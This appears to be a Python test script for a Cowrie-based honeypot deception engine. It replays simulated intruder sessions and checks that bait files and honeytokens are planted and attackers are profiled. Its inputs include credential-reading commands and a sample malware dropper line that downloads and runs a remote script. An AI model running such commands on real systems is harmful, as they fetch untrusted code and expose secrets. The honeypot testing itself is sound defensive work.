"""Drive the deception engine with Cowrie's real filesystem class, without
starting Cowrie. Shows, command by command, what the engine decided.

    python -m tests.test_engine            (from the project root)

Needs the Cowrie package importable; the Cowrie virtualenv's site-packages is
added automatically.
"""

import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
for sp in sorted(ROOT.glob("Honeypot/cowrie-env/lib/python3*/site-packages")):
    sys.path.append(str(sp))

from cowrie.shell.fs import HoneyPotFilesystem  # noqa: E402

from deception import engine  # noqa: E402


class FakeEvents:
    def __init__(self, session, ip):
        self.identity = {"session": session, "src_ip": ip}
        self.log = []

    def dispatch(self, eventid, fmt, **fields):
        self.log.append(dict(fields, eventid=eventid))


class FakeUser:
    uid = 0
    gid = 0


class FakeProtocol:
    def __init__(self, session, ip, version="SSH-2.0-OpenSSH_9.6p1 Ubuntu-3"):
        self.fs = HoneyPotFilesystem("linux-x64-lsb", "/root")
        self.events = FakeEvents(session, ip)
        self.user = FakeUser()
        self.hostname = "web-prod-02"
        self.cmdstack = []
        self._version = version

    def getProtoTransport(self):
        class T:
            pass
        t = T()
        t.otherVersionString = self._version.encode()
        return t


class FakeShell:
    def __init__(self, protocol):
        self.protocol = protocol
        self.cwd = "/root"
        protocol.cmdstack.append(self)


def run_session(commands, session="test01", ip="198.51.100.7", gap=4.0, version=None, quiet=False):
    protocol = FakeProtocol(session, ip, version or "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3")
    shell = FakeShell(protocol)
    clock = [time.time()]

    real_time = engine.time.time
    engine.time.time = lambda: clock[0]
    try:
        for line in commands:
            before = len(protocol.events.log)
            engine.on_command_line(shell, line)
            if line.startswith("cd "):
                shell.cwd = protocol.fs.resolve_path(line[3:].strip().replace("~", "/root"), shell.cwd)
            new = protocol.events.log[before:]
            if not quiet:
                state = protocol._acd_state
                print(f"\n$ {line}    [level {state.level}, score {state.profile.threat_score()}]")
                for e in new:
                    if e["eventid"] == "cowrie.deception.action":
                        print(f"    -> {e['action']:<18} {e['target']}")
            clock[0] += gap
    finally:
        engine.time.time = real_time

    return protocol


def main():
    print("=" * 70)
    print("HUMAN ATTACKER (adaptive)")
    print("=" * 70)
    p = run_session([
        "whoami",
        "uname -a",
        "ls -la /.dockerenv",
        "ls",
        "cat notes.txt",
        "cat ~/.aws/credentials",
        "ip a",
        "cat /etc/hosts",
        "sudo -l",
        "ls /opt",
        "ls /var/backups",
    ])
    fs = p.fs
    s = p._acd_state

    print("\n--- What the attacker's filesystem now contains ---")
    for d in ["/root", "/root/.ssh", "/root/.aws", "/var/backups", "/opt/scripts", "/var/www/html"]:
        if fs.exists(d):
            print(f"{d}: {sorted(fs.listdir(d))}")
    print("/.dockerenv exists:", fs.exists("/.dockerenv"))
    print("\n/root/notes.txt:\n" + fs.file_contents("/root/notes.txt").decode())
    print("/etc/hosts tail:\n" + fs.file_contents("/etc/hosts").decode()[-200:])
    tokens = [e for e in p.events.log if e["eventid"] == "cowrie.deception.honeytoken"]
    print(f"Honeytokens issued: {len(tokens)}  |  profile: {s.profile.summary()}")

    # Checks -------------------------------------------------------------
    assert not fs.exists("/.dockerenv"), "container artefact should be hidden"
    assert fs.exists("/root/notes.txt"), "home listing should plant notes.txt"
    assert fs.exists("/root/.aws/credentials"), "asked-for credentials should exist"
    assert any(n.startswith("db_backup_") for n in fs.listdir("/var/backups"))
    assert s.level == 3, "a human reading bait should reach deep engagement"

    print("\n" + "=" * 70)
    print("CONSISTENCY: directory already listed before bait was due")
    print("=" * 70)
    p2 = run_session(["ls -la /var/backups", "whoami", "id", "cat /etc/shadow", "find / -name '*.sql'",
                      "ls -la /var/backups"], session="test02", ip="198.51.100.8", quiet=True)
    backups = sorted(p2.fs.listdir("/var/backups"))
    print("/var/backups after being listed first:", backups)
    assert not any(n.startswith("db_backup_") for n in backups), "must not appear in a listed dir"

    print("\n" + "=" * 70)
    print("SCRIPTED MALWARE DROPPER")
    print("=" * 70)
    p3 = run_session([
        "cat /proc/cpuinfo | grep name | wc -l",
        "uname -a",
        "cd /tmp; wget http://203.0.113.5/x.sh; chmod +x x.sh; ./x.sh",
    ], session="test03", ip="203.0.113.50", gap=0.3, version="SSH-2.0-libssh_0.9.6")
    s3 = p3._acd_state
    print("profile:", s3.profile.summary())
    assert s3.profile.intent() == "Malware deployment"
    assert s3.profile.stage() == "Execution"

    print("\n" + "=" * 70)
    print("STATIC MODE (baseline): nothing is planted")
    print("=" * 70)
    original = engine.load_settings
    engine.load_settings = lambda protocol=None: {"adaptive": False, "max_level": 3, "mode": "static"}
    try:
        p4 = run_session(["ls", "cat ~/.aws/credentials"], session="test04", ip="198.51.100.9", quiet=True)
    finally:
        engine.load_settings = original
    print("/root:", sorted(p4.fs.listdir("/root")), " .dockerenv:", p4.fs.exists("/.dockerenv"))
    assert not p4.fs.exists("/root/notes.txt")

    print("\nAll engine checks passed.")


if __name__ == "__main__":
    main()
